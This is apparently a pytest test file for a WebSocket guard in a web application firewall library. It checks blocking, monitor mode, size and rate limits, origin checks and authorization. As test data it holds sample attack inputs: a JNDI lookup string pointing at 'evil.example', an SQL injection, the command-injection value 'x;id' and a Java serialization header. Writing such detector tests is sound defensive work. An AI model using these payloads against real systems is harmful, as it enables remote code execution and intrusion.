"""WebSocket messages, checked like request bodies, through a real Starlette app."""

import asyncio
import json
import logging

import pytest

from aiwaf.core.websocket import WebSocketGuard, inspect_message

starlette = pytest.importorskip("starlette")
from starlette.applications import Starlette  # noqa: E402
from starlette.routing import WebSocketRoute  # noqa: E402
from starlette.testclient import TestClient  # noqa: E402
from starlette.websockets import WebSocketDisconnect  # noqa: E402


async def echo(websocket):
    await websocket.accept()
    try:
        while True:
            await websocket.send_text("got " + await websocket.receive_text())
    except WebSocketDisconnect:
        pass


def client(mode="block", max_bytes=None):
    app = Starlette(routes=[WebSocketRoute("/ws", echo)])
    app.add_middleware(WebSocketGuard, mode=mode, max_bytes=max_bytes)
    return TestClient(app)


def test_ordinary_messages_pass_and_an_attack_closes_the_socket(caplog):
    with client().websocket_connect("/ws") as ws:
        ws.send_text("hello there")
        assert ws.receive_text() == "got hello there"
        ws.send_text(json.dumps({"q": "O'Reilly's guide"}))
        assert ws.receive_text().startswith("got ")
        with caplog.at_level(logging.WARNING, logger="aiwaf.websocket"):
            ws.send_text(json.dumps({"q": "${jndi:ldap://evil.example/a}"}))
            with pytest.raises(WebSocketDisconnect) as closed:
                ws.receive_text()
    assert closed.value.code == 1008
    event = json.loads(caplog.records[0].getMessage())
    assert event == {"event": "aiwaf.websocket", "mode": "block", "path": "/ws", "rule": "rce_jndi_lookup"}
    assert "evil.example" not in caplog.text


def test_sql_and_command_injection_in_messages_are_found():
    for message in ["1 OR 1=1", "x;id", b"\xac\xed\x00\x05sr\x00\x11java.util.HashMap"]:
        assert inspect_message(message) is not None, message
    assert inspect_message("ordinary text") is None
    assert inspect_message(None) is None


def test_monitor_logs_and_passes_and_off_checks_nothing(caplog):
    with caplog.at_level(logging.WARNING, logger="aiwaf.websocket"):
        with client("monitor").websocket_connect("/ws") as ws:
            ws.send_text("x;id")
            assert ws.receive_text() == "got x;id"
    assert json.loads(caplog.records[0].getMessage())["mode"] == "monitor"
    with client("off").websocket_connect("/ws") as ws:
        ws.send_text("x;id")
        assert ws.receive_text() == "got x;id"


def test_a_message_too_large_to_check_closes_with_1009():
    with client(max_bytes=64).websocket_connect("/ws") as ws:
        ws.send_text("a" * 500)
        with pytest.raises(WebSocketDisconnect) as closed:
            ws.receive_text()
    assert closed.value.code == 1009


def test_http_requests_pass_through_untouched():
    seen = []

    async def app(scope, receive, send):
        seen.append(scope["type"])

    asyncio.run(WebSocketGuard(app)({"type": "http"}, None, None))
    assert seen == ["http"]


def test_fastapi_exports_the_guard():
    import aiwaf.fast

    assert aiwaf.fast.WebSocketGuard is WebSocketGuard


def test_guard_inherits_app_profile_monitor_unless_overridden(monkeypatch, caplog):
    from types import SimpleNamespace
    from aiwaf.core import profiles

    monkeypatch.delenv("AIWAF_SQL_INJECTION_MODE", raising=False)
    monkeypatch.delenv("AIWAF_PROFILE", raising=False)
    monkeypatch.setattr(profiles, "_active", None)

    # AIWAF_PROFILE=monitor in env puts WebSocketGuard in monitor without disconnecting.
    monkeypatch.setenv("AIWAF_PROFILE", "monitor")
    with caplog.at_level(logging.WARNING, logger="aiwaf.websocket"):
        with client(mode=None).websocket_connect("/ws") as ws:
            ws.send_text("x;id")
            assert ws.receive_text() == "got x;id"
    assert json.loads(caplog.records[-1].getMessage())["mode"] == "monitor"

    # App-level AIWAF_PROFILE=monitor (via profiles.activate or app.state.aiwaf_config) also inherits monitor.
    monkeypatch.delenv("AIWAF_PROFILE", raising=False)
    app = Starlette(routes=[WebSocketRoute("/ws", echo)])
    app.add_middleware(WebSocketGuard)
    app.state.aiwaf_config = {"AIWAF_PROFILE": "monitor"}
    with caplog.at_level(logging.WARNING, logger="aiwaf.websocket"):
        with TestClient(app).websocket_connect("/ws") as ws:
            ws.send_text("x;id")
            assert ws.receive_text() == "got x;id"

    # Explicit AIWAF_SQL_INJECTION_MODE or explicit mode="block" overrides monitor profile.
    monkeypatch.setenv("AIWAF_PROFILE", "monitor")
    monkeypatch.setenv("AIWAF_SQL_INJECTION_MODE", "block")
    with client(mode=None).websocket_connect("/ws") as ws:
        ws.send_text("x;id")
        with pytest.raises(WebSocketDisconnect) as closed:
            ws.receive_text()
    assert closed.value.code == 1008

    monkeypatch.delenv("AIWAF_SQL_INJECTION_MODE", raising=False)
    with client(mode="block").websocket_connect("/ws") as ws:
        ws.send_text("x;id")
        with pytest.raises(WebSocketDisconnect) as closed:
            ws.receive_text()
    assert closed.value.code == 1008

    # App-level explicit AIWAF_SQL_INJECTION_MODE override also wins.
    app2 = Starlette(routes=[WebSocketRoute("/ws", echo)])
    app2.add_middleware(WebSocketGuard)
    app2.state.aiwaf_config = SimpleNamespace(get=lambda k, d=None: {"AIWAF_SQL_INJECTION_MODE": "off"}.get(k, d))
    with TestClient(app2).websocket_connect("/ws") as ws:
        ws.send_text("x;id")
        assert ws.receive_text() == "got x;id"


def test_the_apps_own_setting_outranks_the_environment(monkeypatch):
    from types import SimpleNamespace

    from aiwaf.core.websocket import resolve_websocket_mode

    monkeypatch.setenv("AIWAF_SQL_INJECTION_MODE", "block")
    flask_like = SimpleNamespace(config={"AIWAF_SQL_INJECTION_MODE": "monitor"})
    assert resolve_websocket_mode(app=flask_like) == "monitor"
    assert resolve_websocket_mode("off", app=flask_like) == "off"
    assert resolve_websocket_mode(app=SimpleNamespace(config={})) == "block"



def test_the_asgi_handshake_is_checked_before_the_app(caplog):
    import asyncio

    from aiwaf.core.websocket import HandshakeGate, WebSocketGuard, origin_allowed

    assert origin_allowed("https://a.example.com", ["https://*.example.com"])
    assert not origin_allowed("https://a.example.com:8443", ["https://*.example.com"])
    assert origin_allowed(None, ["https://app.example.com"]) and origin_allowed("https://x", [])
    assert origin_allowed("https://x", ["*"])
    with pytest.raises(ValueError):
        HandshakeGate(max_connections_per_ip=-1)

    entered = []

    async def app(scope, receive, send):
        entered.append((await receive())["type"])
        await send({"type": "websocket.accept"})

    async def authorize(scope):
        return scope.get("query_string") != b"token=bad"

    guard = WebSocketGuard(app, allowed_origins="https://app.example.com", max_connections_per_ip=1, authorize=authorize)

    async def connect(origin=None, query=b"", client=("203.0.113.9", 1)):
        sent = []
        headers = [(b"origin", origin.encode())] if origin else []
        scope = {"type": "websocket", "path": "/ws", "headers": headers, "client": client, "query_string": query}
        queue = [{"type": "websocket.connect"}]

        async def receive():
            return queue.pop(0) if queue else {"type": "websocket.disconnect"}

        async def send(message):
            sent.append(message)

        await guard(scope, receive, send)
        return sent

    with caplog.at_level(logging.WARNING, logger="aiwaf.websocket"):
        assert asyncio.run(connect("https://evil.example")) == [{"type": "websocket.close", "code": 1008}]
        assert asyncio.run(connect(query=b"token=bad")) == [{"type": "websocket.close", "code": 1008}]
        assert asyncio.run(connect("https://app.example.com")) == [{"type": "websocket.accept"}]
    assert entered == ["websocket.connect"]
    # The count is released when the connection ends; at the limit, the next is refused.
    gate = guard.gate
    assert gate.acquire("203.0.113.9") and not gate.acquire("203.0.113.9")
    with caplog.at_level(logging.WARNING, logger="aiwaf.websocket"):
        assert asyncio.run(connect()) == [{"type": "websocket.close", "code": 1008}]
    gate.release("203.0.113.9")
    gate.release("203.0.113.9")
    assert asyncio.run(connect()) == [{"type": "websocket.accept"}]
    rules = [json.loads(record.getMessage())["rule"] for record in caplog.records]
    assert rules == ["websocket_origin", "websocket_unauthorized", "websocket_connection_limit"]
    # Monitor: logged and let in; a scope that doesn't start with connect goes straight on.
    monitored = WebSocketGuard(app, mode="monitor", allowed_origins=["https://app.example.com"])
    guard = monitored
    assert asyncio.run(connect("https://evil.example")) == [{"type": "websocket.accept"}]
    sync_gate = HandshakeGate(authorize=lambda subject: subject == "ok")
    assert sync_gate.refusal_sync(None, "ok") is None and sync_gate.refusal_sync(None, "no") == "websocket_unauthorized"
    assert HandshakeGate(allowed_origins="https://a").refusal_sync("https://b", None) == "websocket_origin"

    async def odd():
        sent = []
        scope = {"type": "websocket", "path": "/ws", "headers": [], "client": None}

        async def receive():
            return {"type": "websocket.disconnect"}

        async def send(message):
            sent.append(message)

        await WebSocketGuard(app, allowed_origins="https://a")(scope, receive, send)
        return sent

    entered.clear()
    asyncio.run(odd())
    assert entered == ["websocket.disconnect"]


def test_a_client_sending_too_fast_is_closed(caplog):
    from aiwaf.core.websocket import MessageRate

    now = [0.0]
    rate = MessageRate(2, 10, clock=lambda: now[0])
    allow = rate.counter()
    assert allow() and allow() and not allow()
    now[0] = 10.0  # The first two have left the window.
    assert allow() and allow() and not allow()
    assert not MessageRate().active
    with pytest.raises(ValueError):
        MessageRate(2, 0)

    app = Starlette(routes=[WebSocketRoute("/ws", echo)])
    app.add_middleware(WebSocketGuard, mode="block", max_messages=2, message_window=60)
    with caplog.at_level(logging.WARNING, logger="aiwaf.websocket"):
        with TestClient(app).websocket_connect("/ws") as ws:
            for text in ("one", "two"):
                ws.send_text(text)
                assert ws.receive_text() == "got " + text
            ws.send_text("three")
            with pytest.raises(WebSocketDisconnect) as closed:
                ws.receive_text()
    assert closed.value.code == 1008
    assert json.loads(caplog.records[-1].getMessage())["rule"] == "websocket_message_rate"
    # Each connection has its own count; off still limits the rate, monitor logs and passes.
    for mode in ("off", "monitor"):
        app = Starlette(routes=[WebSocketRoute("/ws", echo)])
        app.add_middleware(WebSocketGuard, mode=mode, max_messages=1, message_window=60)
        with TestClient(app).websocket_connect("/ws") as ws:
            ws.send_text("one")
            assert ws.receive_text() == "got one"
            ws.send_text("two")
            if mode == "monitor":
                assert ws.receive_text() == "got two"
            else:
                with pytest.raises(WebSocketDisconnect):
                    ws.receive_text()


def test_the_message_rate_comes_from_the_environment(monkeypatch):
    from aiwaf.core.websocket import MessageRate

    monkeypatch.setenv("AIWAF_WEBSOCKET_MAX_MESSAGES", "30")
    monkeypatch.setenv("AIWAF_WEBSOCKET_MESSAGE_WINDOW_SECONDS", "5")
    rate = MessageRate()
    assert (rate.limit, rate.window) == (30, 5.0)
